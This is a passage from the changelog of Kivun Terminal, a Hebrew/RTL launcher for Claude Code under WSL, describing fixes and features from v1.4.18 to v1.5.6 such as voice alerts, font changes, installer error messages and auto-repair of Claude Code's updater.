- The "Ubuntu isn't ready" message now leads with the **restart-first** cause alongside the
  run-as-administrator one. Existing per-step time estimates ("~30-60 seconds", "about 5 to 15
  minutes") are unchanged.

## [1.5.6] - 2026-06-29

### Fixed — "Continue last conversation" no longer kills the terminal on a fresh folder

If you chose **Continue last** in the picker (or pinned `CLAUDE_FLAGS=--continue` in
`config.txt`) and then launched a folder that had **no previous conversation**, Claude Code
printed *"No conversation found to continue"* and exited immediately — the Konsole window
opened and died on its own, looking like the launcher failed to start.

- The launcher (`kivun-launch.sh` and the direct-fallback `kivun-direct.sh`) now detects that
  fast failure and **automatically reopens a fresh Claude session** with the resume flag
  stripped, instead of leaving you with a dead terminal. The retry happens once; a real
  session you worked in and then closed is never retried (a 10-second guard tells the two
  apart). Affects `--continue`/`-c` and `--resume`/`-r`.

### Note — your settings are kept on upgrade

Installing a newer version over an existing one **preserves your `config.txt`** (language,
keyboard, flags, BiDi tunables) and your **saved picker profiles** (`profiles.json` — the
folders/combos you saved). Neither is overwritten or deleted by the upgrade.

## [1.5.5] - 2026-06-28

### Changed — clearer "turn off all voice alerts" guidance (English + Hebrew)

Documented and clarified the single **global** off switch for the voice alerts, so a
non-technical user can silence everything for good without commands:

- **README (English + Hebrew)** gained a "Turn all voice alerts off" / "כיבוי כל ההתראות
  הקוליות" section: the on/off setting is **global** (every project, folder and window — *not*
  per-project/per-profile), takes effect **immediately** with no restart (the flag is re-read
  before every sound), and **survives updates/reinstalls**. Two no-command ways: the picker's
  **Sounds: Off**, or `Sound OFF.cmd`. Because Kivun runs in WSL, the picker writes the
  setting through `wsl -d Ubuntu`, so it applies to every WSL Claude session.
- **Picker** — the 🔊 Sound alerts help text now states plainly that it's a global, instant,
  persistent switch (not per-project).
- Fixed stale Hebrew table rows (`done` was still `Stop`; `permission`/`waiting` now match the
  v1.5.4 reclassification — real tool permissions only; questions/plan approval play *waiting*).

No behavior change to the alert engine — discoverability and wording only.

## [1.5.4] - 2026-06-28

### Fixed — "permission" alert no longer fires for questions / plan approval

The voice alert wired to the `PermissionRequest` hook was playing the **"permission required"**
clip for **every** interactive prompt — including `AskUserQuestion` (multiple-choice question
boxes) and `ExitPlanMode` (plan approval), which aren't real "allow this tool?" requests. That
made it sound like permission was needed when nothing tool-related was being asked.

`play.js` now reads the hook's `tool_name` and, when a `permission` event is actually an
`AskUserQuestion` or `ExitPlanMode` prompt, plays the gentler **"waiting"** clip instead. The
**"permission"** clip now means only a genuine tool-permission request (e.g. a file edit or a
command). The hook payload is read once and reused for both reclassification and the trigger
log, so `alerts.log` records the reclassified alert while still showing the real tool.

## [1.5.3] - 2026-06-28

### Added — voice-alert controls in the folder picker

The picker now has a **🔊 Sound alerts (voice)** section (under **Advanced options**) so you
can manage the voice alerts without hunting for the `.cmd` files:

- **Sounds: On / Off**, **Voice pack: Regular / Funny**, and a **Repeat reminder** toggle
  with a minutes box (clamped to the system's 15-minute maximum).
- **▶ Test Sounds** plays the four alerts (done / permission / waiting / save) in the
  selected pack.

Because Kivun runs Claude inside WSL, its `config.json` lives in the distro's home
(`~/.claude/sounds/`), so the controls read and write it through `wsl -d Ubuntu` (the same
distro the launcher uses). Writes go through `voice.js`, which preserves unknown keys and
re-reads config on every play, so changes **apply immediately, no restart**. The whole
desired state is written in one batched call, so the four fields can't drift apart. These
are **global** settings (every folder, profile and session), and every handler is wrapped
never-to-throw. The section shows a clear note when WSL is unreachable or the sounds aren't
installed yet. Note: WSL audio needs WSLg/PulseAudio, so the **Test** button may be silent
on some machines even though the settings still take effect.

## [1.5.2] - 2026-06-28

### Fixed — installer is now fully idempotent (no duplicate sound hooks)

`configure-sound-hooks.js` now treats **any** of our sound scripts as "ours" when it
de-dupes — the Node `play.js` / `reminder.js` **and** a legacy Python `notify.py` /
`reminder.py` from an earlier hand-install. Before, a machine that already had the
Python prototype wired would end up with **both** systems on every event, so each alert
played (and logged) twice. Now repeat installs — and a Python→Node switch — always
collapse to a single Node hook set.

## [1.5.1] - 2026-06-27

### Added — voice-alert trigger log (`alerts.log`)

`play.js` now records one line per alert to `alerts.log` in the sounds folder: **when**
it fired, **which** project/session triggered it, **why** (the hook event plus the tool
or idle message), and **which** `.wav` actually played. Open it with the new **View
Alert Log** launcher or `node voice.js log`.

This makes a phantom "permission" sound diagnosable at a glance — a real one logs
`event=PermissionRequest`, while a stale-session ghost (a window opened before the hooks
were wired) logs `event=Notification`. Logging never throws and self-trims to the last
2000 lines. `play.js` now also runs `main()` only when invoked directly, so requiring it
from `reminder.js` / `voice.js` no longer fires (or logs) a stray play.

## [1.5.0] - 2026-06-27

### Added — voice alerts (done / permission / waiting / save), regular or funny

Claude Code now speaks short clips so you don't have to watch the screen, each bound to
the moment that actually means it: **done** (on-demand, played when Claude has genuinely
finished, *not* on `Stop`, which fires at the end of every turn), **permission** — the numbered
**1. Yes / 2. No** confirm — on `PermissionRequest` (interactive prompts only, never
auto-approved tools), **waiting** (~60s idle) on `Notification` with
`matcher: "idle_prompt"` so it never fires just because a permission prompt appeared,
and **save** (on-demand) for manual intervention. Each alert has a plain recording and
a joke one — switch with the **Regular / Funny Sounds ON** launchers or
`node ~/.claude/sounds/voice.js mode regular|funny` (clips under `regular/` and
`funny/`, `funny → regular → flat` fallback). An optional repeat reminder (off by
default) re-plays the *waiting* clip every couple of minutes once you've gone idle,
disarming on `UserPromptSubmit` / `PostToolUse` (capped at 15).

Pure **Node.js** plus bundled `.wav` clips — no Python, no PowerShell. The sounds
toolkit ships in `payload/sounds/` (both clip sets) and is deployed to
`~/.claude/sounds/` with its hooks merged into `~/.claude/settings.json` by
`configure-sound-hooks.js` (idempotent; preserves the user's settings across upgrades).
Wired into the Windows installer, `linux/install.sh`, and the WSL launcher
(`kivun-launch.sh`). **Playback inside WSL is best-effort** (`paplay`/`aplay` via WSLg)
and silent-safe; full Windows-from-WSL audio is a planned follow-up. macOS and native
Linux desktops play normally.

### Documented — RTL cost optimizer measured: no token saving (follow-up to #98 / #102 / #84)

The v1.4.27 RTL cost optimizer experiment was measured with paired A/B
testing against real Claude calls (`claude -p --output-format json`,
reading actual `usage.output_tokens`) on **Opus 4.8** and **Sonnet 4.6**,
~110 calls total.

- **Result: no token saving — not even for Hebrew-reply users.** Across
  every configuration the net output-token effect was statistically
  indistinguishable from zero (e.g. Opus 4.8 with extended thinking at
  `--effort xhigh`: −0.5%, 95% CI [−5.8%, +4.8%]; pooled Opus 4.8: +1.9%,
  95% CI [−2.2%, +6.0%]). The English scaffold *adds* input tokens.
- **Why (structural):** a Hebrew answer costs ~31% more tokens than the
  same answer in English (measured), but that "tax" lives in the output
  tokenizer; the optimizer keeps replies in Hebrew (correctly), so it
  cannot reach it, and the "reason in English" lever doesn't move total
  tokens because Claude already reasons efficiently regardless of prompt
  language.
- Action: left **off by default**; docs updated from "savings unproven" to
  the measured "no benefit." Findings posted to PR #102 / #84. The lossless
  normalization and meaning-safety guarantees from #98 are unchanged.

## [1.4.40] - 2026-06-22

### Fixed — statusline "total tokens" now counts the whole session, including sub-agents

`context_window.total_input_tokens/total_output_tokens` (what the statusline used)
only reflect the MAIN agent's current context window, and since Claude Code
v2.1.132 aren't even cumulative — so sub-agent (Task) usage never showed up, and
the number undercounted long sessions. There is no statusline-JSON field that
exposes a subagent-inclusive total, so we compute it: `statusline.mjs` now sums
input+output across the session transcript (`transcript_path`) PLUS the sibling
`<session>/subagents/**/*.jsonl` tree (where Claude Code records sub-agents).
Results are cached per file by size+mtime and parsed incrementally (only new
bytes per render), so it stays cheap; any failure falls back to the old
context-window value so the field can't break.

### Documented — when the status-bar numbers update

README (EN + HE) now explains that the Session / Weekly bars come from Claude's
rate-limit headers, so they refresh only when Claude finishes a reply (after each
answer returns), not on a timer — a value is current as of the most recent
response. (Same note added to the website FAQ + llms-full.txt.)

## [1.4.39] - 2026-06-21

### Fixed — updater auto-repair now runs as a shipped script (the inline form never executed)

v1.4.37/v1.4.38 ran `:_REPAIR_UPDATER` as an inline `wsl -- bash -lc "...; $CC
install; ..."` one-liner. End-to-end CI proved that command never actually
migrated anything: it reached `mkdir` but `$CC install` silently failed on the
cmd.exe -> WSL quoting path (the same class of breakage that makes the launcher
ship every other multi-step step as a `.sh` file). So the auto-repair shipped
non-functional in v1.4.37/38 (new-install prevention was unaffected and worked).

- The repair logic now lives in a shipped **`payload/kivun-repair-updater.sh`**,
  CRLF-normalized and run via `wsl %WSL_USER_FLAG% bash <script>` — exactly how
  `kivun-install-claude.sh` is run, which is immune to cmd quoting. Verified
  end-to-end locally in WSL (migrate once, second run is a no-op).
- It now runs as the resolved non-root user, after `INST_WSL` + the CRLF fix +
  user detection (moved from `:claude_present`).
- Detection stays filesystem-based (system slot present, `~/.local/bin` empty),
  one-shot via `~/.kivun/updater-repaired`, always exits 0.
- CI: the real-WSL `test-updater-repair-migrates-root-install` job now passes;
  static-lint asserts the script is shipped, CRLF-fixed, NSIS-packaged, and
  carries the guard/detection/install invariants.

## [1.4.38] - 2026-06-21

### Fixed — updater auto-repair now detects by filesystem slot (robust + CI-tested)

Follow-up to v1.4.37's `:_REPAIR_UPDATER`. Its detection used
`command -v claude` in a login shell, which can resolve to a `/mnt/c` Windows
binary (the same reason the launcher's presence check carries the line-315
`grep -v ^/mnt/` guard). The repair now checks the actual system slots
(`/usr/local/bin/claude`, `/usr/bin/claude`) directly and runs that exact
binary's `install` to migrate to user-writable `~/.local/bin` — no PATH/login
dependence, no `command -v`. Same one-shot marker guard. This also made the
behavior deterministic, so the new real-WSL CI job
`test-updater-repair-migrates-root-install` (which fought the old command-based
detection plus an auto-create/restart race) now validates the branch reliably.

## [1.4.37] - 2026-06-21

### Fixed — npm fallback no longer breaks Claude Code auto-update (users stuck on an old version)

When Anthropic's official installer (`claude.ai/install.sh`) failed, the launcher
and the NSIS installer fell back to `npm install -g @anthropic-ai/claude-code`
**run as root**, so Claude landed in root-owned `/usr/local/lib/node_modules`.
The runtime non-root user could run it but **could not write** there, so every
auto-update failed (`no_permissions`) and the user was frozen on an old version,
with a permanent red status-line warning: `Auto-update failed: no write
permission to npm prefix · Run /doctor`.

- **New installs:** the npm fallback now installs node/npm as root but installs
  claude-code as the **default user** into a **user-owned prefix** (`~/.npm-global`,
  added to `PATH` via `.bashrc`). Auto-update works. This matches `/doctor`'s own
  remediation. (`installer/Kivun_Terminal_Setup.nsi`, `payload/kivun-terminal.bat`.)
- **Existing broken installs:** the launcher now runs a one-time auto-repair
  (`:_REPAIR_UPDATER`) — if Claude resolves under `/usr/local` or `/usr/bin` it
  runs Anthropic's native installer `claude install` once (no sudo), migrating the
  binary to user-writable `~/.local/bin`. Guarded by a marker
  (`~/.kivun/updater-repaired`) so it runs at most once, and non-fatal so it never
  blocks launch.
- The launcher presence checks and the wrapper's `resolve-claude-bin.js` now also
  search `~/.npm-global/bin`, so a fallback install is never reported as "missing".

## [1.4.36] - 2026-06-18

### Fixed — launcher no longer breaks when the default WSL distro isn't Ubuntu (Docker Desktop)

The launcher converted Windows paths to WSL paths with a **bare `wsl wslpath`**,
which resolves against the user's **default** WSL distro, but ran every real
operation against **Ubuntu**. When the default distro was Docker Desktop's
`docker-desktop` (which mounts `C:` at `/mnt/host/c` instead of `/mnt/c`), the
converted path pointed somewhere that doesn't exist inside Ubuntu, so the Claude
auto-install and the launch both failed silently (`No such file or directory`,
exit 127). One root cause, many symptoms. The launcher now pins a single
`DISTRO=Ubuntu` knob for **both** path conversion and execution, so it works
regardless of the user's default distro. `kivun-diagnostics.cmd` now probes
Ubuntu explicitly too (no more false "bash: not found" on Docker-Desktop hosts).

### Fixed — new Konsole tabs/windows now inherit the Kivun profile (RTL + light theme)

The launcher opened its first window with `konsole --profile KivunTerminal`, but
that flag only governs that one session — new tabs/windows fell back to Konsole's
**Built-in** profile (black background, BiDi off), so Hebrew rendered left-aligned
and the user had to right-click → Switch Profile every time. The installer/launcher
now writes `DefaultProfile=KivunTerminal.profile` into `~/.config/konsolerc`, making
Kivun the default for every new tab and window.

### Fixed — install script CRLF safety

`kivun-install-claude.sh` is now stripped of CR line endings before it runs (it was
missing from the line-ending fix list), preventing the same exit-127 class of error
on first install.

### Changed — clearer installer error messages (admin vs. internet)

When Ubuntu packages can't be installed, the most common real cause is the installer
not being **Run as Administrator** (so first-time WSL/Ubuntu setup never finished),
not "no internet." The installer now pre-checks that Ubuntu is reachable and leads
with the "Run as administrator" guidance instead of sending users to chase a network
problem.

### Added — optional Authenticode code signing (reduces antivirus false positives)

The Windows build can now sign both `KivunTerminal.exe` and `Kivun_Terminal_Setup.exe`
when a `CODE_SIGN_PFX_BASE64` (+ `CODE_SIGN_PFX_PASSWORD`) secret is present; without
the secret the build is unsigned exactly as before. The launcher also ships an
`asInvoker` application manifest. Both reduce the SmartScreen/Defender false-positive
"virus detected" heuristics. A code-signing certificate still has to be purchased and
added as a secret to activate signing.

## [1.4.35] - 2026-06-16

### Fixed — Miriam Mono CLM now actually installs on Ubuntu (was silently falling back to FreeMono)

v1.4.34 made Miriam Mono CLM the default font but installed it from the **wrong
package name**. The Culmus fonts are packaged as `fonts-culmus` on Debian, but on
**Ubuntu** (what WSL runs) the package is **`culmus`**. The installer asked for
`fonts-culmus`, which Ubuntu cannot locate, so the font never installed and every
fresh machine fell back to **FreeMono**.

It was worse than a missing font: `fonts-culmus` was requested on the **same**
`apt-get install` line as `x11-utils`, and apt aborts the *entire* command (exit
code 100) when one package name is unknown. That is the **"Failed to install
x11-utils (code 100)"** dialog some users saw during setup, the same single
root cause behind both the popup and the wrong font.

- **Windows installer** (`Kivun_Terminal_Setup.nsi`): the Hebrew font now installs
  in its **own** step (`[4b/7]`), separate from the x11 tools, trying `culmus`
  first and `fonts-culmus` second. It is best-effort: if both fail, FreeMono still
  renders Hebrew, so there is no error dialog and the install is not aborted.
- **`linux/install.sh`** (apt path): same `culmus || fonts-culmus` fallback, with
  the FreeMono fallback installed on its own line so a bad Culmus name can no
  longer take it down too.
- **No launcher change needed**: each profile writer re-checks `fc-list` on every
  launch, so existing v1.4.34 users get Miriam Mono CLM automatically on the next
  start once Culmus is present — `sudo apt-get install -y culmus` is enough, no
  reinstall required.

## [1.4.34] - 2026-06-16

### Changed — default terminal font is now Miriam Mono CLM (12pt), FreeMono fallback

The Konsole profile pins **Miriam Mono CLM** (a Hebrew-first monospace from the
Culmus package) at size 12. Its Hebrew glyphs fill the cell tightly, avoiding the
split-apart gaps that proportional Hebrew fonts show once Konsole locks every glyph
to a fixed cell. The installer now installs `fonts-culmus`; each profile writer picks
Miriam Mono CLM when `fc-list` finds it and otherwise falls back to the always-present
**FreeMono**, so a failed Culmus install degrades cleanly. Re-evaluated every launch,
so installing Culmus later upgrades the font on the next start.

### Fixed — "Continue last" / "Pick from history" in the folder picker now resume

The picker's conversation choice (`--continue` / `--resume`) was shown in the flag
preview but dropped at launch, because the flags written to `config.txt` deliberately
exclude conversation flags (to avoid crashing right-click launches on folders with no
prior session). The choice is now written to a one-shot sidecar that the launcher
applies to that single launch only, then deletes. Picker resume works, with no leak
into right-click launches.

### Removed — VcXsrv support (Konsole always uses WSLg)

VcXsrv was leftover from before WSLg handled X11 display and Alt+Shift keyboard
switching on modern Windows 11 + WSL2. Removed the installer's VcXsrv section,
welcome and component text, the `USE_VCXSRV` config option, the launcher's VcXsrv
display branch, `kivun.xlaunch`, and the VcXsrv troubleshooting doc. Alt+Shift keeps
working via WSLg.

## [1.4.33] - 2026-06-16

### Fixed — corrected the misleading "a moving bar means it is working" line

The v1.4.29 install banner (and the README / install guide) said "a moving bar
means it is working." That was misleading both ways: during the package
download the NSIS progress bar can **sit still for several minutes** (normal,
not a freeze), and conversely the bar looked nearly full while the installer
was actually **stuck** waiting on a hidden prompt. A real user read the stuck,
full-looking bar as "working" and waited 15+ minutes.

- `installer/Kivun_Terminal_Setup.nsi` banner, `README.md` (English + Hebrew),
  and `docs/README_INSTALLATION.md` now say: the bar may sit still during the
  download (that's normal), and the install is finished **only** when the
  **Finish** button / "Installation Complete" appears.

## [1.4.32] - 2026-06-15

### Changed — bigger default terminal font

Bumped the default Konsole font size from **11 to 13** (`payload/kivun-launch.sh`,
`Font=FreeMono,13`) for more comfortable, readable text out of the box. Users
can still adjust it any time via Konsole: Settings → Edit Current Profile →
Appearance → Select Font.

## [1.4.31] - 2026-06-15

### Fixed — Hebrew now renders consistently (gappy letters on fresh installs)

The Konsole profile pinned `Font=DejaVu Sans Mono`, whose Hebrew glyphs are
narrow inside the monospace cell, so Hebrew showed with wide gaps between
letters on a fresh machine (a word like קריפטו visually split apart). It
looked fine only on machines that happened to already have a nicer Hebrew
font installed — there, "DejaVu Sans Mono" fell back to FreeMono. Same
profile string, different rendered font, so the look was inconsistent
machine to machine.

- The installer now installs **`fonts-freefont-ttf`** (provides **FreeMono**,
  whose Hebrew fills the cell tightly), and the Konsole profile
  (`payload/kivun-launch.sh`) pins **`Font=FreeMono`**. Hebrew now renders the
  same on every install, independent of what other fonts a machine has.
- Trade-off: FreeMono's Latin/code glyphs look slightly more dated than
  DejaVu's, accepted because Kivun is a Hebrew-first RTL terminal and
  consistent, tight Hebrew is the priority.

## [1.4.30] - 2026-06-15

### Fixed — elevated WSL install no longer hangs on a hidden "create a user" window

The elevated WSL step ran `wsl --install` **without** `--no-launch`. Bare
`wsl --install` installs WSL and then *launches* Ubuntu, which opens an
interactive **"Create a default Unix user account:"** prompt in the elevated
console. `ExecShellWait` waits for that process to exit, but it sits on the
prompt forever waiting for keyboard input, so the installer appeared **frozen
with a progress bar that never moved**, and nothing told the user that a
separate window needed their input (or to close it). A real user got stuck
here past 15 minutes.

- `installer/Kivun_Terminal_Setup.nsi` now elevates `wsl --install --no-launch`,
  so WSL + Ubuntu install **without** the interactive prompt. The non-root
  user is created non-interactively afterward by `kivun-ensure-user.sh` (as it
  already was on the normal path). No blocking window, nothing to close.

## [1.4.29] - 2026-06-15

### Changed — install progress now tells users how long it takes and not to close

During the long phase that installs Ubuntu packages, Konsole and Claude
Code inside WSL, the installer showed only the generic "Please wait while
Kivun Terminal is being installed" with a moving bar and no time estimate.
A real user, mid-install, did not know whether to keep waiting or close the
window. (Per-step hints like "~30-60 seconds" and "3-8 minutes" were already
in the detail log, but there was no upfront total.)

- `installer/Kivun_Terminal_Setup.nsi` now prints a clear banner at the start
  of the Konsole/Claude phase: it takes about **5 to 15 minutes**, a moving
  bar means it is working, **leave the window open**, and it is finished only
  when a **Finish** button appears and the title changes to "Installation
  Complete". Follows the v1.4.28 effort to make the installer self-explanatory.

## [1.4.28] - 2026-06-15

### Changed — "WSL install not started" now tells users exactly what to do (Run as administrator)

When the elevated `wsl --install` step fails to start, the installer used to
say only "WSL install not started" and jump straight to "open Terminal as
Administrator and run wsl --install". On a real machine this caused a support
round-trip: the user was already on the `Sysnative`-fixed path (so it was not
the old WOW64 bug), the separate UAC prompt had silently failed (no window
appeared), and the fix turned out to be simply re-running the installer itself
as administrator.

- The failure dialog (`installer/Kivun_Terminal_Setup.nsi`) now leads with the
  proven fix: **close the window, right-click the installer, choose "Run as
  administrator", run it again.** That completes the WSL install in one go on a
  machine where the user has admin rights.
- It then explains the two remaining cases plainly: if "Run as administrator"
  asks for a password the user does not have, it is a locked-down work PC and
  IT must run `wsl --install` once; if antivirus blocks the download, use the
  bundled offline `offline-install.cmd`.
- The Cancel-path message ("install WSL yourself later") got the same
  Run-as-administrator hint as its easiest option, for consistency.
- No flow change, message text only. The diagnostic log path is unchanged.

## [1.4.27] - 2026-06-11

### Added — RTL cost optimizer experiment, rebuilt correctly (closes #98; continues PR #84 by @zuwasi)

An **off-by-default experiment** that rewrites PIPED Hebrew/Arabic prompts
before they reach Claude Code: strips niqqud/diacritics and invisible
direction marks, collapses whitespace (fenced code untouched), and wraps
the **full request verbatim** in a short English reasoning frame.

- Fixes both #84 correctness blockers by construction: there is no TUI
  optimizer (interactive typing is never touched — piped stdin only), and
  there are no intent templates (nothing can substitute or truncate the
  user's request; a regression test pins the exact "remove CMake" case #84
  inverted).
- The default stdin path is byte-identical to previous releases — the
  optimizer module is not even loaded unless `KIVUN_RTL_COST_OPTIMIZER=on`.
- Honest accounting: the stderr estimate can go NEGATIVE (the scaffold adds
  input tokens); docs say plainly that savings are unproven and the
  experiment measures output-token impact. Per-prompt metrics (never prompt
  text) append to `~/.local/state/kivun-terminal/rtl-cost-optimizer.jsonl`.
- Knobs documented in `config.txt`; propagated on both Windows and Linux.

## [1.4.26] - 2026-06-10

### Added — native launcher: no more black window flash (continuation of PR #83 by @zuwasi)

Double-clicking Kivun Terminal used to flash a black cmd window (minimized,
but visible) and leave a minimized console on the taskbar for the whole
session. Both are gone.

- New **`launcher/`** builds **`KivunTerminal.exe`** — a ~150 KB native
  launcher that runs `kivun-terminal.bat` in a console with **no window at
  all** (`CREATE_NO_WINDOW`). It is a deliberately thin shell: every check
  the launcher performs (config, folder picker, WSL health, Claude
  auto-install, root guard, WSLENV) stays in the battle-tested `.bat`.
- The desktop shortcut, Start-menu shortcut, Explorer right-click entries,
  and the installer's "Launch now" checkbox now target the exe. Konsole is
  the only window the user ever sees.
- **Failures stay visible**: the exe waits for the bat's exit code and pops
  a MessageBox with the last lines of `LAUNCH_LOG.txt` when it is non-zero —
  no silent-failure regression (the v1.1.0 lesson).
- The bat gained `KIVUN_HIDDEN` guards: interactive prompts are skipped with
  safe defaults, and the WSL bridge launches via `start /B` so no taskbar
  console appears. Launched directly (visible console), behavior is
  byte-identical to before.
- New Start-menu shortcut **"Kivun Terminal (console)"** runs the same bat
  with a visible console — diagnostics aid and the fallback if an antivirus
  ever quarantines the unsigned exe.
- CI builds the exe (vswhere → MSVC, any edition) before packaging, and a
  new `validate-launcher-windows` job drives the exe → hidden-bat chain
  against real WSL, asserting env propagation, spaced-path argument
  forwarding, and exit-code propagation.

## [1.4.25] - 2026-06-10

### Added — offline / antivirus-safe WSL+Ubuntu install path (for locked-down PCs)

Some corporate antivirus (we confirmed **McAfee Web Protection** on a real PC) blocks
the large WSL download that Microsoft's `wsl --install` performs — so the normal
install can't complete. There's now a fallback that needs **no downloads at all**.

- New **`offline/offline-install.cmd`** installs WSL2 + Ubuntu from two official local
  files using only native, Microsoft-signed tooling — `dism` to enable the features,
  `msiexec` for the signed WSL runtime MSI, and `wsl --install --from-file` for the
  Ubuntu image. No PowerShell, no Microsoft Store, no downloads during install, so
  antivirus has nothing to block. It checks firmware virtualization first and resumes
  across the reboot WSL needs.
- The two files come straight from the vendors — the WSL MSI from
  <https://github.com/microsoft/WSL/releases> and the Ubuntu 24.04 image from
  <https://releases.ubuntu.com/noble/> — documented in **`offline/README.md`**.
- The installer now **bundles `offline-install.cmd`** (in Core, so it survives an
  aborted WSL step), and its "WSL/Ubuntu install failed" messages **point to it**
  instead of dead-ending — so a user whose antivirus blocked the download has a clear,
  reliable next step.

## [1.4.24] - 2026-06-10

### Fixed — keyboard opens in your current language; Alt+Shift switching is reliable

The terminal used to always start on the Hebrew (primary RTL) keyboard, and the
`setxkbmap` toggle was applied *before* the Konsole window had focus — so on WSLg
the very first **Alt+Shift** could be missed and it felt "stuck on Hebrew".

- Kivun now **opens in the language you're currently using**: it reads the active
  layout WSLg forwards from Windows (`setxkbmap -query`) and puts that group first
  (English-first if it can't tell), so the terminal is immediately ready for the
  language you're on. Both English and your RTL layout stay one **Alt+Shift** apart.
- The layout + Alt+Shift toggle are **re-applied the moment the Konsole window
  appears/gets focus**, so the first keystroke registers — no more dead first press.
- Dropped the misleading `Keyboard mode: WSLg (Alt+Shift may not work)` message and
  corrected the troubleshooting docs (WSLg handles Alt+Shift on modern Windows 11;
  VcXsrv is only a rare fallback).

## [1.4.23] - 2026-06-10

### Fixed — terminal window never opened on the newest Ubuntu (Qt6 Konsole dropped --name)

On a PC that pulled a brand-new Ubuntu (the `resolute` archive — Qt6 Konsole
under Wayland), the launcher's `konsole --name kivun-terminal …` aborted with
`Unknown option 'name'`, so the window closed instantly and Claude never
appeared — even though WSL, Ubuntu, the user, Claude and Konsole were all fine.
The bash log showed it plainly: `konsole: Unknown option 'name'.`

- `payload/kivun-launch.sh` now **probes once** whether this Konsole accepts
  `--name` and only passes it when it does — in both the live launch and the
  `.desktop` Exec. On Qt6/Wayland it launches without `--name`, losing only the
  custom WM_CLASS (taskbar icon grouping) while the window opens normally. On
  older (Qt5) Konsole nothing changes.

## [1.4.22] - 2026-06-10

### Fixed — Ubuntu had no non-root user, so Claude (which won't run as root) couldn't launch

A real PC reached the very end — virtualization on, WSL + Ubuntu installed,
Claude downloaded fine *inside* WSL (confirming antivirus does **not** block
WSL2-internal downloads) — then dead-ended: Ubuntu installed via
`wsl --install --no-launch` contains **only root**, and Claude Code refuses to
run as root. The launcher could only print `adduser` commands for the user to
type by hand (which this project's "never tell users to run cmd" rule forbids).

Now a non-root user is created **automatically**:

- New `payload/kivun-ensure-user.sh` (idempotent): creates user `kivun`, gives
  it passwordless sudo, and sets it as the WSL default via `/etc/wsl.conf`. Both
  the installer and launcher run it by piping it in (`type … | wsl --user root
  -- bash -s`), which dodges all NSIS/cmd/bash quoting of the sudoers parens
  (the `.sh` is LF via `.gitattributes`).
- `installer/Kivun_Terminal_Setup.nsi` (SEC_WSL) runs it right after Ubuntu
  installs and restarts the distro, so WSLg is owned by `kivun` and Claude
  installs into the user's home (not `/root`).
- `payload/kivun-terminal.bat` now **auto-creates** the user when it finds none
  (replacing the old manual-command dialog) and continues; if it still can't, it
  points the user at Kivun Diagnostics instead of cmd instructions.

## [1.4.21] - 2026-06-10

### Added — bundled "Kivun Diagnostics" report tool + clear test/report instructions

Users who hit a problem had no easy way to capture diagnostics or to know how to
report back — only the private on-site kit did. Now every install ships a
one-click report tool and tells users how to test and where to send a report.

- New `payload/kivun-diagnostics.cmd`, installed in the **Core** section (so it
  exists even if a later section aborts — e.g. virtualization off) with a
  **"Kivun Diagnostics"** Start Menu shortcut. One click writes
  `Kivun-Report.txt` to the Desktop (Kivun + Windows version, the virtualization
  verdict, WSL status/version/distros, antivirus present, in-WSL claude/node, and
  the install log), opens it in Notepad, and tells the user to **email it to
  noambbb@gmail.com** (or attach it to a GitHub issue). No admin, no PowerShell,
  no downloads; nothing is sent automatically.
- The Finish page now explains how to **test** (launch Kivun, message Claude) and
  how to report; the virtualization-off and Claude-install-failed dialogs both
  point at Kivun Diagnostics + the contact.
- Uninstaller removes the tool and its shortcut. `FALLBACK_VERSION` and all
  version stamps bumped to 1.4.21.

### Note — the installer is intentionally small

`Kivun_Terminal_Setup.exe` (~370 KB) is a *launcher*: it sets up WSL, Ubuntu,
Konsole and Claude at runtime rather than bundling them. A fully-offline build
that carries WSL + Ubuntu is a separate, still-pending option, gated on the
"do downloads work inside WSL" test.

## [1.4.20] - 2026-06-09

### Changed — clearer, per-manufacturer BIOS steps in the virtualization help

The "turn on virtualization" dialog (added in 1.4.19) now lists the BIOS/Setup
key **by PC maker** instead of a generic "often F2/F10/Del/Esc", so users don't
have to guess:

- Dell / ASUS / Acer → **F2**
- Lenovo → **F1, F2, or the Novo button**
- HP → **Esc, then F10**
- Other / desktops → **Del (or F2)**

Mirrored in the on-site test kit (`diagnose.cmd` `[2b]` verdict,
`offline-install.cmd` `[0/4]` gate, `OFFLINE-INSTALL.md` STEP 0).

### Fixed — stale fallback version in the folder picker

`payload/folder-picker.hta`'s `FALLBACK_VERSION` was still `1.4.10` (used only
when the installed `VERSION` file is missing, so it never affected normal
installs). Bumped to 1.4.20 in lockstep with `VERSION`, and the release
consistency sweep now covers `.hta` too.

## [1.4.19] - 2026-06-09

### Added — clear "turn on virtualization" guidance instead of a silent reboot loop

A real user PC (Windows 10 Home, a 2018 Lenovo) had **hardware virtualization
disabled in firmware** — `systeminfo` showed `Virtualization Enabled In
Firmware: No`. WSL2 runs Linux inside a lightweight Hyper-V utility VM, which
**cannot start** without that firmware switch. So `wsl --install` succeeded and
asked for a reboot, but every distro boot afterward failed — and the installer
could only keep asking to reboot and re-run. The user had no way to learn the
real cause.

No software (this installer included) is permitted to flip the firmware
virtualization switch — only the user can, in BIOS/UEFI setup. So the installer
now **detects this up front and explains exactly what to do**, in plain
language, instead of looping:

- New pre-flight in `installer/Kivun_Terminal_Setup.nsi` (`CheckVirtualization`)
  runs before any WSL work. Detection is **locale-independent**: it decides
  purely from `findstr` exit codes on `wmic`'s non-localized TRUE/FALSE output
  (`Win32_Processor.VirtualizationFirmwareEnabled` and
  `Win32_ComputerSystem.HypervisorPresent`) — never parsing localized text, and
  never parsing wsl.exe's UTF-16 output (which `findstr` can't read). It blocks
  only when firmware VT is explicitly FALSE **and** no hypervisor is already
  running (a running hypervisor means VT is actually on). Machines where `wmic`
  is absent (some Win11 24H2+) simply proceed rather than being false-blocked.
- When VT is off, `ShowVirtualizationHelp` shows a clear dialog: restart →
  Setup/BIOS key → enable "Virtualization" / "Intel VT-x" / "SVM Mode" → save →
  re-run. The installer then stops cleanly instead of looping.

### Fixed — installer UI displayed the wrong version

`PRODUCT_VERSION` in the NSI was pinned at `1.4.15` while `VERSION` (the release
source of truth) had advanced, so recent releases' welcome/finish pages and the
Add/Remove Programs entry showed **v1.4.15**. The build does not inject the
version, so the NSI version strings (and the docs' title stamps) are now bumped
in lockstep with `VERSION` (1.4.19).

## [1.4.18] - 2026-06-09

### Fixed — endless WSL reinstall/reboot loop (detection probe couldn't see the WSL it just installed)

v1.4.17 fixed the elevated `wsl --install` (via Sysnative), so WSL now installs.
But after the reboot the installer **reinstalled WSL and asked to reboot again,
forever**. The real-PC log was conclusive — `wsl --version exit=error` on *every*
run, including right after a successful install + reboot:

```
Elevated wsl --install finished; reboot required
=== install started ===            (after reboot)
wsl --version exit=error           ← never sees the WSL it just installed
